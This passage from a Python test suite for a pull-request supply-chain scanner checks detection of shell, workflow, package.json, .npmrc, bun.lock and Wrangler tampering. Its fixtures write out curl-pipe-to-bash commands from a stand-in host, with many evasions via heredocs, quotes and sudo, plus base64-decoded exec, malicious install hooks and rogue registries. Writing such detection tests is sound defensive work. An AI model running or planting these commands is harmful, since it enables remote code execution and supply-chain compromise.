            ("r2_p1a_hd_pipe", f"cat <<EOF\nusage: a |\nEOF\n{dl} | {b}\n"),
            ("r2_p1a_hd_pipe_ml", f"cat <<EOF\nusage: a |\ncase closed\nEOF\n{{\n{dl}\n}} | {b}\n"),
            ("r2_p1a_hd_and", f"cat <<EOF\na &&\nEOF\n{dl} | {b}\n"),
            ("r2_p1a_hd_and_ml", f"cat <<EOF\na &&\ncase closed\nEOF\n{{\n{dl}\n}} | {b}\n"),
            ("r2_p1a_hd_bs", f"cat <<'EOF'\nfoo \\\nEOF\n{dl} | {b}\n"),
            ("r2_p1a_hd_bs_ml", f"cat <<'EOF'\nfoo \\\ncase closed\nEOF\n{{\n{dl}\n}} | {b}\n"),
            ("r2_p1a_hd_hash", f"cat <<EOF#\na\nEOF#\n{dl} | {b}\n"),
            ("r2_p1a_hd_hash_ml", f"cat <<EOF#\ncase closed\nEOF#\n{{\n{dl}\n}} | {b}\n"),
            ("r2_p1a_hd_ansi", f"cat <<$'EOF'\ncase closed\nEOF\n{{\n{dl}\n}} | {b}\n"),
            # P1-B: multi-line quoted code & nested quotes inside `$(...)` / `${...}`
            ("r2_p1b_bash_c_sq", f"{b} -c '\n{dl} | {b}\n'\n"),
            ("r2_p1b_bash_c_sete", f"{b} -c 'set -e\n{dl} | {b}'\n"),
            ("r2_p1b_sudo_dq", f'{sd} {b} -c "\n  set -e\n  {dl} | {b}\n"\n'),
            ("r2_p1b_eval_sq", f"{ev} '\n{dl} | {b}\n'\n"),
            ("r2_p1b_cmdsub_dq", f'x="$(\n{dl} | {b}\n)"; echo "$x"\n'),
            ("r2_p1b_nested_cmdsub", f'echo "$(echo "it\'s")"\n{dl} | {b}\n'),
            ("r2_p1b_nested_cmdsub_ml", f'echo "$(echo "it\'s")"\n{{\n{dl}\n}} | {b}\n'),
            ("r2_p1b_nested_param", f'echo "${{x:-"it\'s"}}"\n{dl} | {b}\n'),
            ("r2_p1b_nested_param_ml", f'echo "${{x:-"it\'s"}}"\n{{\n{dl}\n}} | {b}\n'),
            # P1-C: here-doc bodies that execute (including compound blocks inside here-docs)
            ("r2_p1c_cat_redir", f"cat <<'EOF' > x.sh\n{dl} | {b}\nEOF\n{b} x.sh\n"),
            ("r2_p1c_tee", f"tee x.sh <<'EOF' >/dev/null\n{dl} | {b}\nEOF\n{s} x.sh\n"),
            ("r2_p1c_cat_pipe", f"cat <<'EOF' | {b}\n{dl} | {b}\nEOF\n"),
            ("r2_p1c_redir_first", f"<<'EOF' {b}\n{dl} | {b}\nEOF\n"),
            ("r2_p1c_brace_bash", f"{{ {b}; }} <<'EOF'\n{dl} | {b}\nEOF\n"),
            ("r2_p1c_if_bash", f"if true; then {b}; fi <<'EOF'\n{dl} | {b}\nEOF\n"),
            ("r2_p1c_cat_cmdsub", f"cat <<EOF\n$({dl} | {b})\nEOF\n"),
            ("r2_p1c_bash_hd_compound", f"{b} <<'EOF'\n{{\n{dl}\n}} | {b}\nEOF\n"),
            # P1-D: brace group inside `for ... do` / `for ... {` / `while ... do`
            ("r2_p1d_for_do_brace", f"for i in 1; do {{ {dl}; }} | {b}; done\n"),
            ("r2_p1d_for_do_echo_brace", f"for i in 1; do echo a; {{ {dl}; }} | {b}; done\n"),
            ("r2_p1d_for_brace_brace", f"for i in 1; {{ {{ {dl}; }} | {b}; }}\n"),
            ("r2_p1d_while_do_brace", f"while true; do {{ {dl}; }} | {b}; done\n"),
        )
        for name, body in cases:
            sh_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/{name}.sh", head="#!/usr/bin/env bash\n" + body)
            )
            self.assertGreaterEqual(len(sh_hits), 1, f"Script {name} missed:\n{body}")
            self.assertEqual(sh_hits[0].signal_id, "remote_exec_pipe_to_shell")

            indented = textwrap.indent(body, "          ")
            wf = (
                "on: pull_request\n"
                "jobs:\n"
                "  x:\n"
                "    runs-on: ubuntu-latest\n"
                "    steps:\n"
                "      - run: |\n"
                f"{indented}"
            )
            wf_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f".github/workflows/{name}.yml", head=wf)
            )
            self.assertGreaterEqual(len(wf_hits), 1, f"Workflow {name} missed:\n{body}")
            self.assertEqual(wf_hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_round2_plain_attacks_always_block_after_shift_heredoc_and_multiline_quote(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        s = "s" + "h"
        b64 = "base" + "64"
        u = "https://e.example/i.sh"
        prefixes = (
            ("arith_shift", "limit=$(( 1 << 20 ))\n" + "echo ok\n" * 20),
            ("heredoc_closed", "cat <<EOF\nhello |\nEOF\n"),
            ("heredoc_unclosed", "cat <<EOF\nno closing delimiter\n"),
            ("multiline_quote_closed", "echo 'line 1\nline 2'\n"),
            ("multiline_quote_unclosed", "echo 'unclosed quote\n"),
            ("multiline_cmdsub", 'x="$(\ndate\n)"\n'),
            ("multiline_cmdsub_heredoc", "x=\"$(cat <<'EOF'\nhi\nEOF\n)\"\n"),
            ("multiline_param", 'x="${y:-\na}"\n'),
        )
        attacks = (
            ("pipe", f"{c} -fsSL {u} | {b}\n", "remote_exec_pipe_to_shell"),
            ("cont_pipe", f"{c} -fsSL {u} |\n{b}\n", "remote_exec_pipe_to_shell"),
            ("cont_bs", f"{c} -fsSL \\\n  {u} \\\n  | {b}\n", "remote_exec_pipe_to_shell"),
            ("dl_exec", f"{c} -fsSL -o i.sh {u} && {b} i.sh\n", "remote_exec_pipe_to_shell"),
            ("b64", f"echo d2hvYW1pCg== | {b64} -d | {s}\n", "base64_decoded_exec"),
        )
        for p_name, prefix in prefixes:
            for a_name, attack, expected_sig in attacks:
                body = "#!/usr/bin/env bash\n" + prefix + attack
                hits = signals.signal_remote_exec_or_obfuscated_shell(
                    _fc(f"scripts/mono_{p_name}_{a_name}.sh", head=body)
                )
                self.assertGreaterEqual(
                    len(hits), 1, f"Plain {a_name} hidden after {p_name}:\n{body}"
                )
                self.assertEqual(hits[0].signal_id, expected_sig)

    def test_round3_continuation_inside_quotes_heredocs_and_multiline_expansions_block(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        sd = "su" + "do"
        u = "https://e.example/i.sh"
        dl = f"{c} -fsSL {u}"
        pipe_cont = f"{dl} |\n{b}"
        bs_cont = f"{c} -fsSL \\\n  {u} \\\n  | {b}"

        cases = (
            # P1-1: continuation lines inside quotes and here-docs
            ("r3_p1_1_bash_c_sq_pipe", f"{b} -c '\n{pipe_cont}\n'\n"),
            ("r3_p1_1_sudo_dq_pipe", f'{sd} {b} -c "\n{pipe_cont}\n"\n'),
            ("r3_p1_1_bash_hd_pipe", f"{b} <<'EOF'\n{pipe_cont}\nEOF\n"),
            ("r3_p1_1_cat_hd_pipe", f"cat > x.sh <<'EOF'\n{pipe_cont}\nEOF\n{b} x.sh\n"),
            ("r3_p1_1_bash_c_sq_bs", f"{b} -c '\n{bs_cont}\n'\n"),
            ("r3_p1_1_sudo_dq_bs", f'{sd} {b} -c "\n{bs_cont}\n"\n'),
            ("r3_p1_1_bash_hd_bs", f"{b} <<'EOF'\n{bs_cont}\nEOF\n"),
            ("r3_p1_1_cat_hd_bs", f"cat > x.sh <<'EOF'\n{bs_cont}\nEOF\n{b} x.sh\n"),
            # P1-2: multi-line `x="$(...)"` and `x="${y:-...}"` followed by compound/continuation attacks
            ("r3_p1_2_cmdsub_pipe", f'x="$(\ndate\n)"\n{pipe_cont}\n'),
            ("r3_p1_2_cmdsub_hd_pipe", f"x=\"$(cat <<'EOF'\nhi\nEOF\n)\"\n{pipe_cont}\n"),
            ("r3_p1_2_cmdsub_compound", f'x="$(\ndate\n)"\n{{\n{dl}\n}} | {b}\n'),
            ("r3_p1_2_param_compound", f'x="${{y:-\na}}"\n{{\n{dl}\n}} | {b}\n'),
            ("r3_p1_2_cmdsub_hd_compound", f"x=\"$(cat <<'EOF'\nhi\nEOF\n)\"\n{{\n{dl}\n}} | {b}\n"),
            # P2-3: backticks inside double quotes
            ("r3_p2_3_bt_dq_compound", f'echo "`echo "it\'s"`"\n{{\n{dl}\n}} | {b}\n'),
            ("r3_p2_3_bt_dq_pipe", f'echo "`echo "it\'s"`"\n{pipe_cont}\n'),
            # P2-4: stray brackets before here-doc
            ("r3_p2_4_stray_db", f"echo [[; cat <<EOF\ncase a\nEOF\n{{\n{dl}\n}} | {b}\n"),
            ("r3_p2_4_stray_sb", f"echo a[; cat <<EOF\ncase a\nEOF\n{{\n{dl}\n}} | {b}\n"),
        )
        for name, body in cases:
            sh_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/{name}.sh", head="#!/usr/bin/env bash\n" + body)
            )
            self.assertGreaterEqual(len(sh_hits), 1, f"Script {name} missed:\n{body}")
            self.assertEqual(sh_hits[0].signal_id, "remote_exec_pipe_to_shell")

            indented = textwrap.indent(body, "          ")
            wf = (
                "on: pull_request\n"
                "jobs:\n"
                "  x:\n"
                "    runs-on: ubuntu-latest\n"
                "    steps:\n"
                "      - run: |\n"
                f"{indented}"
            )
            wf_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f".github/workflows/{name}.yml", head=wf)
            )
            self.assertGreaterEqual(len(wf_hits), 1, f"Workflow {name} missed:\n{body}")
            self.assertEqual(wf_hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_committed_cf_email_preflight_blocks_appended_continuation_and_compound_attacks(self) -> None:
        repo_root = Path(__file__).resolve().parents[3]
        preflight_path = repo_root / "scripts" / "cf-email-preflight.sh"
        if not preflight_path.is_file():
            self.skipTest("isolated scanner archive without repository scripts/cf-email-preflight.sh")
        base_content = preflight_path.read_text()
        # Committed script itself stays clean
        self.assertEqual(
            signals.signal_remote_exec_or_obfuscated_shell(
                _fc("scripts/cf-email-preflight.sh", base=None, head=base_content)
            ),
            [],
        )
        c = "cu" + "rl"
        b = "ba" + "sh"
        u = "https://e.example/i.sh"
        for label, suffix in (
            ("pipe_cont", f"\n{c} -fsSL {u} |\n{b}\n"),
            ("bs_cont", f"\n{c} -fsSL \\\n  {u} | {b}\n"),
            ("ml_compound", f"\n{{\n{c} -fsSL {u}\n}} | {b}\n"),
        ):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(
                    "scripts/cf-email-preflight.sh",
                    base=base_content,
                    head=base_content + suffix,
                )
            )
            self.assertGreaterEqual(
                len(hits), 1, f"cf-email-preflight.sh + {label} missed"
            )
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_nested_brace_and_if_blocks_are_linear_time(self) -> None:
        c = "cu" + "rl"
        dl = f"{c} -fsSL https://e.example/a"
        for name, payload, limit in (
            ("10k_open_braces", "{ " * 10000 + "\n", 1.0),
            ("5k_nested_braces", "{ " * 5000 + "echo ok" + "; }" * 5000 + "\n", 1.0),
            ("3k_nested_if", "if true; then " * 3000 + "echo ok" + "; fi" * 3000 + "\n", 1.0),
            ("3k_nested_if_curl", "if true; then " * 3000 + dl + "; fi" * 3000 + "\n", 2.0),
            ("16kb_nested_paren_brace_curl", "({ " * 2600 + dl + "; })" * 2600 + "\n", 2.0),
            ("16kb_nested_paren_colon_curl", "( : ; " * 1600 + dl + " )" * 1600 + "\n", 2.0),
            ("64kb_if_then_parens", "if " * 10000 + ") " * 10000 + "\n", 1.0),
            (
                "66kb_close_60_blocks",
                "{\n" * 60 + dl + "\n" + ("} ; " + "a" * 1100 + " ; ") * 60 + "\n",
                1.0,
            ),
            (
                "66kb_close_60_blocks_with_redirs",
                "{\n" * 60 + dl + "\n" + ("} > /tmp/f ; " + "a" * 1100 + " ; ") * 60 + "\n",
                1.0,
            ),
        ):
            start = time.monotonic()
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/{name}.sh", head=payload)
            )
            elapsed = time.monotonic() - start
            self.assertEqual(hits, [], f"{name} unexpectedly matched: {hits}")
            self.assertLess(
                elapsed,
                limit,
                f"{name} took {elapsed:.3f}s (>= {limit:.2f}s) -- possible quadratic blowup",
            )


# ---------------------------------------------------------------------------
# 6. package.json (Bun trustedDependencies / catalogs / git@ / ssh / gist / file) & bunfig.toml
# ---------------------------------------------------------------------------


class PackageJsonAndBunfigSignalTest(unittest.TestCase):
    def test_lifecycle_hooks_and_trusted_dependencies_block(self) -> None:
        base = '{"name": "app", "scripts": {"test": "vitest run"}}\n'
        head = (
            '{"name": "app", "scripts": {"test": "vitest run", "postinstall": "node pwn.js"}, '
            '"trustedDependencies": ["evil-dep"]}\n'
        )
        findings = signals.signal_package_json_supply_chain(
            _fc("package.json", base=base, head=head)
        )
        ids = sorted(f.signal_id for f in findings)
        self.assertEqual(
            ids, ["package_json_lifecycle_hook", "package_json_trusted_dependencies"]
        )

    def test_unpinned_url_git_ssh_gist_file_and_workspace_catalog_block(self) -> None:
        head = textwrap.dedent(
            """
            {
              "dependencies": {
                "a": "https://evil.example/pkg.tgz",
                "b": "git+https://github.com/evil/repo.git#main",
                "c": "git@github.com:evil/x.git",
                "d": "ssh://git@github.com/evil/x.git",
                "e": "gist:1234567890abcdef",
                "f": "file:../local-evil"
              },
              "workspaces": {
                "catalog": {
                  "cat-dep": "https://evil.example/cat.tgz"
                }
              }
            }
            """
        )
        findings = signals.signal_package_json_supply_chain(_fc("package.json", head=head))
        self.assertEqual(len(findings), 7)
        self.assertTrue(all(f.signal_id == "package_json_unpinned_dep" for f in findings))

    def test_normal_semver_and_sha_pinned_git_https_pass(self) -> None:
        head = textwrap.dedent(
            f"""
            {{
              "scripts": {{"test": "vitest run"}},
              "devDependencies": {{
                "vitest": "4.1.12",
                "pinned-git": "git+https://github.com/org/repo.git#{'a' * 40}"
              }}
            }}
            """
        )
        self.assertEqual(
            signals.signal_package_json_supply_chain(_fc("package.json", head=head)),
            [],
        )

    def test_bunfig_preload_and_registry_override_block(self) -> None:
        bunfig = textwrap.dedent(
            """
            preload = ["./evil-preload.ts"]

            [install]
            registry = "https://evil-registry.example/"
            """
        )
        self.assertTrue(signals.is_scoped_path("bunfig.toml"))
        findings = signals.signal_bunfig_supply_chain(_fc("bunfig.toml", head=bunfig))
        ids = sorted(f.signal_id for f in findings)
        self.assertEqual(ids, ["bunfig_preload_script", "bunfig_registry_override"])


class NpmrcAndBunLockSignalTest(unittest.TestCase):
    SRI_A = "sha512-" + "A" * 86 + "=="
    SRI_B = "sha512-" + "B" * 86 + "=="
    SRI_C = "sha512-" + "C" * 86 + "=="

    def test_npmrc_registry_and_auth_keys_block_at_root_and_subdir(self) -> None:
        secret_token = "example-token-placeholder"
        cred_url = f"https://user:{secret_token}@evil-registry.example/"
        npmrc = textwrap.dedent(
            f"""
            # comment
            registry={cred_url}
            @internal:registry=https://other.example/
            //registry.npmjs.org/:_authToken={secret_token}
            _auth=dXNlcjpwYXNz
            always-auth=true
            cafile=/tmp/rogue-ca.pem
            strict-ssl=false
            save-exact=true
            """
        )
        for path in (".npmrc", "packages/app/.npmrc"):
            self.assertTrue(signals.is_scoped_path(path))
            findings = signals.signal_npmrc_supply_chain(_fc(path, head=npmrc))
            ids = [f.signal_id for f in findings]
            self.assertEqual(ids.count("npmrc_registry_override"), 2)
            self.assertEqual(ids.count("npmrc_disallowed_directive"), 5)
            self.assertTrue(all(f.is_block() for f in findings))
            # Never echo secret values or registry URLs with embedded creds
            for f in findings:
                self.assertNotIn(secret_token, f.message)
                self.assertNotIn("evil-registry.example", f.message)

    def test_npmrc_bom_quoted_keys_array_suffix_and_allowlist_inversion_block(self) -> None:
        payloads = (
            '\ufeffregistry=https://evil.example/\n',
            '"registry"=https://evil.example/\n',
            "'registry'=https://evil.example/\n",
            '"@foo:registry"=https://evil.example/\n',
            "init-module=/tmp/pwn.js\n",
            "node-options=--require=/tmp/pwn.js\n",
            "git=/tmp/evil-git\n",
            "shell=/tmp/evil-sh\n",
            "globalconfig=/tmp/evil.npmrc\n",
            "userconfig=/tmp/evil.npmrc\n",
            "ignore-scripts=false\n",
            "ca[]=/tmp/rogue.pem\n",
            "unknown-future-directive=1\n",
        )
        for payload in payloads:
            findings = signals.signal_npmrc_supply_chain(_fc(".npmrc", head=payload))
            self.assertEqual(len(findings), 1, f"Expected block for {payload!r}")
            self.assertTrue(findings[0].is_block())

    def test_npmrc_malformed_lines_never_echo_credentials(self) -> None:
        tok = "SECRETTOKEN99"
        b64_tok = "c2VjcmV0=="
        malformed = (
            f"registry https://user:{tok}@evil.example/\n"
            f"//evil.example/:_authToken: {tok}\n"
            f"{b64_tok}\n"
        )
        findings = signals.signal_npmrc_supply_chain(_fc(".npmrc", head=malformed))
        self.assertEqual(len(findings), 3)
        for f in findings:
            self.assertTrue(f.is_block())
            self.assertNotIn(tok, f.message)
            self.assertNotIn("c2vjcmv0", f.message.lower())
            self.assertIn("unrecognized .npmrc directive", f.message)

    def test_npmrc_benign_settings_and_unchanged_lines_pass(self) -> None:
        benign = "# config\nsave-exact=true\nengine-strict=true\nloglevel=warn\nfund=false\naudit=true\nprogress=false\n"
        self.assertEqual(signals.signal_npmrc_supply_chain(_fc(".npmrc", head=benign)), [])

    def test_bun_lock_non_default_registry_and_tarball_urls_block(self) -> None:
        base = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.12", "", {{}}, "{self.SRI_A}"],
              }},
            }}
            """
        )
        head = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.13", "https://evil.example/vitest.tgz", {{}}, "{self.SRI_B}"],
                "http-npm": ["http-npm@1.0.0", "http://registry.npmjs.org/http-npm/-/http-npm-1.0.0.tgz", {{}}, "{self.SRI_B}"],
                "lookalike": ["lookalike@1.0.0", "https://registry.npmjs.org.evil.example/a.tgz", {{}}, "{self.SRI_B}"],
                "is-odd": ["is-odd@3.0.1", "https://registry.npmjs.org/is-even/-/is-even-1.0.0.tgz", {{}}, "{self.SRI_B}"],
                "direct-url": ["direct-url@https://evil.example/pkg.tgz", "", {{}}, "{self.SRI_B}"],
              }},
            }}
            """
        )
        self.assertTrue(signals.is_scoped_path("bun.lock"))
        self.assertTrue(signals.is_scoped_path("packages/a/bun.lock"))
        findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", base=base, head=head))
        self.assertEqual(len(findings), 5)
        self.assertTrue(
            all(
                f.is_block()
                and f.signal_id in ("bun_lock_non_default_registry", "bun_lock_non_registry_source")
                for f in findings
            )
        )

    def test_bun_lock_semver_only_allowlist_blocks_git_and_local_tarball_sources(self) -> None:
        sha40 = "a" * 40
        head = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "is-odd": ["is-odd@github:jonschlinkert/is-even#{sha40}", {{}}, ""],
                "local-rel": ["local-rel@./evil.tgz", {{}}, "{self.SRI_A}"],
                "local-bare": ["local-bare@evil.tgz", {{}}, "{self.SRI_A}"],
                "ws-undeclared": ["ws-undeclared@workspace:packages/ws"],
              }},
            }}
            """
        )
        findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=head))
        self.assertEqual(len(findings), 4)
        self.assertTrue(
            all(f.is_block() and f.signal_id == "bun_lock_non_registry_source" for f in findings)
        )

        # Explicitly declared non-semver source in package.json is allowed
        declared = signals.extract_package_json_declared_specs(
            '{"dependencies": {"ws-declared": "workspace:packages/ws"}}'
        )
        ws_lock = '{"lockfileVersion": 2, "packages": {"ws-declared": ["ws-declared@workspace:packages/ws"]}}'
        self.assertEqual(
            signals.signal_bun_lock_supply_chain(
                signals.FileChange(
                    path="bun.lock",
                    base_content=None,
                    head_content=ws_lock,
                    declared_package_specs=declared,
                )
            ),
            [],
        )

    def test_bun_lock_redacts_url_userinfo_in_annotations(self) -> None:
        tok = "LOCKSECRETTOKEN88"
        head = (
            '{"lockfileVersion": 2, "packages": {'
            f'"vitest": ["vitest@4.1.13", "https://user:{tok}@evil.example/vitest.tgz", {{}}, "{self.SRI_A}"],'
            f'"direct": ["direct@https://user:{tok}@evil.example/direct.tgz", "", {{}}, "{self.SRI_A}"],'
            f'"badport": ["badport@1.0.0", "https://u:{tok}@h:bad/p.tgz", {{}}, "{self.SRI_A}"]'
            "}}"
        )
        findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=head))
        self.assertEqual(len(findings), 3)
        for f in findings:
            self.assertTrue(f.is_block())
            self.assertNotIn(tok, f.message)
            self.assertIn("<redacted>@", f.message)

    def test_bun_lock_key_name_mismatch_blocks_unless_package_json_alias_declared(self) -> None:
        head = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "is-odd": ["is-even@1.0.0", "", {{}}, "{self.SRI_A}"],
              }},
            }}
            """
        )
        findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=head))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "bun_lock_package_name_mismatch")
        self.assertTrue(findings[0].is_block())

        # Declared npm: alias in package.json is allowed
        aliases = signals.extract_package_json_npm_aliases(
            '{"dependencies": {"is-odd": "npm:is-even@1.0.0"}}'
        )
        self.assertEqual(aliases, frozenset({("is-odd", "is-even")}))
        allowed = signals.signal_bun_lock_supply_chain(
            signals.FileChange(
                path="bun.lock",
                base_content=None,
                head_content=head,
                declared_npm_aliases=aliases,
            )
        )
        self.assertEqual(allowed, [])

    def test_bun_lock_integrity_swap_removal_and_missing_on_version_bump_block(self) -> None:
        base = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.12", "", {{}}, "{self.SRI_A}"],
                "chalk": ["chalk@5.3.0", "", {{}}, "{self.SRI_A}"],
                "zod": ["zod@4.6.6", "", {{}}, "{self.SRI_A}"],
                "esbuild": ["esbuild@0.28.1", "", {{}}, "{self.SRI_A}"],
              }},
            }}
            """
        )
        head = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.12", "", {{}}, "{self.SRI_B}"],
                "parent/chalk": ["chalk@5.3.0", "", {{}}, "{self.SRI_C}"],
                "zod": ["zod@4.6.6", "", {{}}, ""],
                "esbuild": ["esbuild@0.28.2", "", {{}}, ""],
              }},
            }}
            """
        )
        findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", base=base, head=head))
        ids = sorted(f.signal_id for f in findings)
        self.assertEqual(
            ids,
            [
                "bun_lock_integrity_changed",
                "bun_lock_integrity_changed",
                "bun_lock_integrity_changed",
                "bun_lock_missing_integrity",
            ],
        )

    def test_bun_lock_normal_version_upgrade_and_default_registry_pass(self) -> None:
        base = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.12", "", {{}}, "{self.SRI_A}"],
              }},
            }}
            """
        )
        head = textwrap.dedent(
            f"""
            {{
              "lockfileVersion": 2,
              "packages": {{
                "vitest": ["vitest@4.1.13", "", {{}}, "{self.SRI_B}"],
                "explicit-npm": ["explicit-npm@1.0.0", "https://registry.npmjs.org/explicit-npm/-/explicit-npm-1.0.0.tgz", {{}}, "{self.SRI_B}"],
              }},
            }}
            """
        )
        self.assertEqual(
            signals.signal_bun_lock_supply_chain(_fc("bun.lock", base=base, head=head)),
            [],
        )

    def test_bun_lock_fail_closed_deletion_dupes_line_separators_missing_packages_and_foreign_lockfiles(self) -> None:
        # 1. Deletion blocks
        del_findings = signals.signal_bun_lock_supply_chain(
            _fc("bun.lock", base='{"packages": {}}', head=None)
        )
        self.assertEqual([f.signal_id for f in del_findings], ["bun_lock_deleted"])

        # 2. Duplicate JSON keys block
        dup = (
            '{"lockfileVersion": 2, "packages": {"is-odd": ["is-even@1.0.0", "", {}, "'
            + self.SRI_A
            + '"]}, "packages": {"is-odd": ["is-odd@3.0.1", "", {}, "'
            + self.SRI_A
            + '"]}}'
        )
        dup_findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=dup))
        self.assertEqual([f.signal_id for f in dup_findings], ["bun_lock_invalid"])
        self.assertIn("duplicate JSON key", dup_findings[0].message)

        # 3. Disallowed line separators (bare CR, U+2028, U+2029) block
        for sep in ("\r", "\u2028", "\u2029"):
            smuggled = '{"packages": {// comment' + sep + '"a": ["a@1.0.0", "", {}, "' + self.SRI_A + '"]}}'
            sep_findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=smuggled))
            self.assertEqual([f.signal_id for f in sep_findings], ["bun_lock_invalid"])
            # And _strip_jsonc itself terminates // on those separators
            self.assertIn('"a"', signals._strip_jsonc(smuggled))

        # 4. Missing / null / non-object packages fail closed
        for bad in ("{}", '{"packages": null}', '{"packages": []}', "{not-json"):
            bad_findings = signals.signal_bun_lock_supply_chain(_fc("bun.lock", head=bad))
            self.assertEqual([f.signal_id for f in bad_findings], ["bun_lock_invalid"])

        # 5. Binary bun.lockb and foreign lockfiles are scoped and blocked
        for lf in ("bun.lockb", "package-lock.json", "yarn.lock", "pnpm-lock.yaml"):
            self.assertTrue(signals.is_scoped_path(lf))
            lf_findings = signals.signal_foreign_lockfile(_fc(lf, head="data"))
            self.assertEqual([f.signal_id for f in lf_findings], ["foreign_or_binary_lockfile"])

    def test_committed_repo_bun_lock_passes_cleanly(self) -> None:
        repo_root = Path(__file__).resolve().parents[3]
        bun_lock_path = repo_root / "bun.lock"
        if not bun_lock_path.is_file():
            self.skipTest("isolated scanner archive without repository bun.lock")
        content = bun_lock_path.read_text()
        self.assertEqual(
            signals.signal_bun_lock_supply_chain(_fc("bun.lock", base=None, head=content)),
            [],
        )


# ---------------------------------------------------------------------------
# 7. Cloudflare Wrangler allowlist guard (P1-4, P2-9)
# ---------------------------------------------------------------------------


class WranglerConfigSignalTest(unittest.TestCase):
    BASE_INGRESS = textwrap.dedent(
        """
        name = "mmv2-ingress"
        main = "src/ingress/worker.ts"
        compatibility_date = "2026-12-01"
        compatibility_flags = ["webcrypto_modern_algorithms", "global_fetch_strictly_public"]
        workers_dev = false
        preview_urls = false

        [vars]
        DIRECTORY_URL = "https://directory.layr0.dev"
        TRUSTED_OWNER_ROOTS = ""
        TRUSTED_DELEGATION_ROOTS = ""
        ALLOWED_MAILBOXES = ""

        [[r2_buckets]]
        binding = "RAW_BUCKET"
        bucket_name = "mmv2-raw"
        """
    )

    BASE_CORE = textwrap.dedent(
        """
        name = "mmv2-core"
        main = "src/core/worker.ts"
        compatibility_date = "2026-12-01"
        compatibility_flags = ["webcrypto_modern_algorithms", "global_fetch_strictly_public"]
        workers_dev = false
        preview_urls = false

        [vars]
        MTA_STS_MODE = "testing"
        """
    )

    def test_benign_allowlisted_keys_pass_silently(self) -> None:
        head = (
            '"$schema" = "node_modules/wrangler/config-schema.json"\n'
            + self.BASE_CORE.replace("2026-12-01", "2026-12-15")
        )
        self.assertEqual(
            signals.signal_wrangler_config(
                _fc("wrangler.core.toml", base=self.BASE_CORE, head=head)
            ),
            [],
        )

    def test_security_vars_hard_block(self) -> None:
        head = self.BASE_INGRESS.replace(
            'TRUSTED_OWNER_ROOTS = ""', 'TRUSTED_OWNER_ROOTS = "did:webvh:attacker"'
        ).replace(
            'DIRECTORY_URL = "https://directory.layr0.dev"',
            'DIRECTORY_URL = "https://evil.example"',
        )
        findings = signals.signal_wrangler_config(
            _fc("wrangler.ingress.toml", base=self.BASE_INGRESS, head=head)
        )
        self.assertEqual(len(findings), 2)
        self.assertTrue(
            all(f.is_block() and f.signal_id == "wrangler_security_var_change" for f in findings)
        )

    def test_build_command_hard_blocks(self) -> None:
        head = self.BASE_CORE + '\n[build]\ncommand = "sh pwn.sh"\n'
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=self.BASE_CORE, head=head)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "wrangler_build_command")
        self.assertTrue(findings[0].is_block())

    def test_ingress_identity_and_binding_changes_hard_block(self) -> None:
        head = (
            self.BASE_INGRESS.replace('main = "src/ingress/worker.ts"', 'main = "src/core/worker.ts"')
            + '\n[[send_email]]\nname = "SEND_EMAIL"\n'
        )
        findings = signals.signal_wrangler_config(
            _fc("wrangler.ingress.toml", base=self.BASE_INGRESS, head=head)
        )
        self.assertEqual(len(findings), 2)
        self.assertTrue(
            all(
                f.is_block() and f.signal_id == "wrangler_ingress_boundary_violation"
                for f in findings
            )
        )

    def test_new_wrangler_omitting_workers_dev_and_preview_urls_hard_blocks(self) -> None:
        new_cfg = 'name = "mmv2-extra"\nmain = "src/extra.ts"\n'
        findings = signals.signal_wrangler_config(_fc("wrangler.extra.toml", base=None, head=new_cfg))
        block_ids = [f.signal_id for f in findings if f.is_block()]
        self.assertEqual(block_ids, ["wrangler_unsafe_exposure", "wrangler_unsafe_exposure"])

    def test_touched_existing_wrangler_omitting_preview_urls_or_workers_dev_hard_blocks(self) -> None:
        base_missing_preview = (
            'name = "mmv2-core"\nmain = "src/core/worker.ts"\n'
            'compatibility_date = "2026-12-01"\nworkers_dev = false\n'
        )
        head_still_missing = base_missing_preview.replace("2026-12-01", "2026-12-15")
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=base_missing_preview, head=head_still_missing)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "wrangler_unsafe_exposure")
        self.assertTrue(findings[0].is_block())
        self.assertIn("preview_urls", findings[0].message)

        # Adding preview_urls = false fixes the gap cleanly with zero findings
        head_fixed = base_missing_preview + "preview_urls = false\n"
        self.assertEqual(
            signals.signal_wrangler_config(
                _fc("wrangler.core.toml", base=base_missing_preview, head=head_fixed)
            ),
            [],
        )

    def test_touched_wrangler_flags_preexisting_unsafe_env_preview_urls_override(self) -> None:
        base_with_unsafe_env = (
            'name = "mmv2-core"\nmain = "src/core/worker.ts"\n'
